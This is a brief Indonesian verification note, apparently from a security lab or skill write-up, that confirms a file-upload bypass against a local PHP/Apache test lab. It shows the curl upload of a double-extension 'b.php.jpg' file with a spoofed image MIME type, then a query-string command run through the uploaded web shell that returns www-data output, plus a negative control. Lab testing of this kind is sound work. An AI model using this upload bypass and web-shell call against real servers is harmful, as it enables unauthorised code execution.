# Verifikasi

- Frontmatter: lolos `yaml_check` + `skill_lint`.
- Lab: bypasslab (php 8.2-apache + AddHandler, port 8880).
- Bukti: `-F "f=@/tmp/b.php.jpg;type=image/jpeg"` → `ext=ok mime=ok` lalu `saved b.php.jpg`;
  pemanggilan `/uploads/b.php.jpg?c=id` → `BYPASS uid=33(www-data) gid=33(www-data) groups=33(www-data)`.
- Kontrol negatif: `x.jpg` tanpa kode PHP tampil sebagai gambar/teks, bukan `BYPASS`.
